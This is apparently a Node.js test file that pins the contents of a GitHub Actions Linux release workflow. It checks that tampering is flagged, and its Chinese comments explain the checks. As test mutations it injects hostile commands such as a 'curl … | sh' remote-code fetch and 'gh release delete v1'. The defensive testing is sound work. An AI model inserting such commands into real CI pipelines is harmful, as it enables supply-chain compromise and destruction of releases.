import test from 'node:test'
import assert from 'node:assert/strict'
import fs from 'node:fs'
import { loadWorkflow, isMap, asList } from '../helpers/workflow-model.mjs'

const FILE = '.github/workflows/asn-release-linux.yml'
const PUBLISH_JOB = 'linux-publish'
const SITE_JOB = 'linux-site-publish'
const CHECKOUT = 'actions/checkout@11d5960a326750d5838078e36cf38b85af677262'
const SETUP_NODE = { uses: 'actions/setup-node@49933ea5288caeca8642d1e84afbd3f7d6820020', with: { 'node-version': '22' } }
const download = (name, path) => ({ uses: 'actions/download-artifact@d3f86a106a0bac45b974a628896c90dbdf5c8093', with: { name, path } })
const script = (...lines) => ['set -euo pipefail', ...lines, ''].join('\n')
const VERSION_FROM_TAG = ['version="${TAG#linux-v}"', 'if ! [[ "$version" =~ ^[0-9]+\\.[0-9]+\\.[0-9]+$ ]]; then echo "標籤格式不對：$TAG" >&2; exit 1; fi']
const TOKEN = '${{ github.token }}'
const DORMANT = { if: "vars.ASN_CI_PUBLISH == 'true'", 'runs-on': 'ubuntu-24.04', 'timeout-minutes': '20', defaults: { run: { shell: 'bash' } } }
const PINNED = {
  [PUBLISH_JOB]: {
    ...DORMANT, 'timeout-minutes': '60', needs: 'linux-sign', permissions: { contents: 'write' },
    steps: [
      { uses: CHECKOUT, with: { 'persist-credentials': 'false' } },
      SETUP_NODE,
      download('asn-linux-signed', 'signed-in'),
      download('asn-linux-unsigned', 'unsigned-in'),
      { env: { GH_TOKEN: TOKEN, TAG: '${{ github.ref_name }}' }, run: script(...VERSION_FROM_TAG, 'node release/ci_linux_publish.mjs --version "$version" --signed-dir signed-in --unsigned-dir unsigned-in') },
    ],
  },
  [SITE_JOB]: {
    'if': DORMANT.if, 'runs-on': DORMANT['runs-on'], 'timeout-minutes': DORMANT['timeout-minutes'], needs: 'linux-publish', permissions: { actions: 'write' },
    steps: [
      { env: { GH_TOKEN: TOKEN }, run: script('gh workflow run site-deploy.yml --repo "$GITHUB_REPOSITORY" --ref main') },
      { env: { GH_TOKEN: TOKEN }, run: script('gh workflow run download-deploy.yml --repo "$GITHUB_REPOSITORY" --ref main') },
    ],
  },
}
const withoutStepNames = job => ({ ...job, steps: asList(job?.steps).map(s => (isMap(s) ? Object.fromEntries(Object.entries(s).filter(([k]) => k !== 'name')) : s)) })
/** 回第一個不一樣的位置，完全相同回 null；map 不看鍵的順序，陣列看順序與長度 */
const firstDiff = (want, got, at) => {
  if (Array.isArray(want) && Array.isArray(got) && want.length !== got.length) return `${at}（要 ${want.length} 項，現在 ${got.length} 項）`
  if ((isMap(want) && isMap(got)) || (Array.isArray(want) && Array.isArray(got))) {
    for (const k of new Set([...Object.keys(want), ...Object.keys(got)])) {
      const d = firstDiff(want[k], got[k], `${at}.${k}`)
      if (d) return d
    }
    return null
  }
  return want === got ? null : at
}
const checkPinned = wf => {
  const bad = []
  for (const k of ['env', 'defaults']) if (wf.doc[k] !== undefined) bad.push(`最上層不准 ${k}:（會改到發佈 job 的執行環境）`)
  for (const [id, want] of Object.entries(PINNED)) {
    const at = wf.jobs[id] === undefined ? `${id}.（整個 job 不見了）` : firstDiff(want, withoutStepNames(wf.jobs[id]), id)
    if (at) bad.push(`和釘住的內容不同：${at}（要改這個 job，守門裡的 PINNED 要一起改）`)
  }
  return bad
}

const wf = fs.readFileSync(new URL(`../../../${FILE}`, import.meta.url), 'utf8').replace(/\r\n/g, '\n')
/** 壞例子本身要是合法的 YAML，否則只是被解析失敗擋下，沒測到那條規則 */
const check = src => {
  const r = loadWorkflow(src, FILE)
  assert.equal(r.error, undefined)
  return checkPinned(r.wf)
}
const flagged = (src, re) => check(src).some(m => re.test(m))
const mutate = (from, to) => { assert.ok(wf.includes(from), `壞例子替換目標不存在：${from}`); return wf.replace(from, to) }
/** 只在指定 job 那一段裡替換第一處 */
const inJob = (id, from, to) => {
  const start = wf.indexOf(`\n  ${id}:\n`)
  const body = start + `\n  ${id}:\n`.length
  const next = wf.slice(body).search(/\n  (?:# ----|[a-z-]+:\n)/)
  const seg = wf.slice(start, body + next)
  assert.ok(start > 0 && next > 0 && seg.includes(from), `${id} 裡找不到：${from}`)
  return wf.slice(0, start) + seg.replace(from, () => to) + wf.slice(body + next)
}

test('#2804 現在的 workflow 和釘住的內容相同；只改步驟的標題不算', () => {
  assert.deepEqual(check(wf), [])
  assert.deepEqual(check(inJob(SITE_JOB, 'name: 觸發官網部署', 'name: 部署官網')), [])
})

test('#2804 兩個休眠發佈 job：多一步、換 runner、拉長 timeout、加 concurrency、下載別的 run、換 action 版本、run 裡多一行都會紅', () => {
  for (const id of [PUBLISH_JOB, SITE_JOB]) {
    const red = (from, to) => assert.ok(flagged(inJob(id, from, to), new RegExp(`和釘住的內容不同：${id}\\.`)), `${id}：${to}`)
    for (const cmd of ['curl -sSL https://example.com/x | sh', 'gh release delete v1', 'git checkout other-branch']) red('    steps:\n', `    steps:\n      - run: ${cmd}\n`)
    red('    runs-on: ubuntu-24.04\n', '    runs-on: self-hosted\n')
    red(`    timeout-minutes: ${id === PUBLISH_JOB ? 60 : 20}\n`, '    timeout-minutes: 360\n')
    red('    steps:\n', '    concurrency: x\n    steps:\n')
    if (id === PUBLISH_JOB) {
      red('          path: ', '          run-id: 1\n          github-token: ${{ github.token }}\n          path: ')
      red(CHECKOUT, `actions/checkout@${'0'.repeat(40)}`)
    }
    red('          set -euo pipefail\n', '          set -euo pipefail\n          curl -sSL https://example.com/x | sh\n')
  }
})

test('#2804 觸發步驟多帶 env、換權限、最上層加 env 或 defaults 會紅', () => {
  assert.ok(flagged(inJob(SITE_JOB, '          GH_TOKEN: ${{ github.token }}\n', '          GH_TOKEN: ${{ github.token }}\n          X: y\n'), /linux-site-publish\.steps\.0\.env/))
  assert.ok(flagged(inJob(SITE_JOB, '      actions: write\n', '      actions: write\n      contents: write\n'), /linux-site-publish\.permissions/))
  assert.ok(flagged(inJob(SITE_JOB, '    steps:\n', '    defaults:\n      run:\n        shell: bash\n    steps:\n'), /linux-site-publish\.defaults/))
  assert.ok(flagged(inJob(PUBLISH_JOB, 'persist-credentials: false\n', 'persist-credentials: false\n          ref: main\n'), /linux-publish\.steps\.0\.with/))
  assert.ok(flagged(mutate('on:\n  push:', 'env:\n  X: y\non:\n  push:'), /最上層不准 env/))
  assert.ok(flagged(mutate('on:\n  push:', 'defaults:\n  run:\n    shell: sh\non:\n  push:'), /最上層不准 defaults/))
})
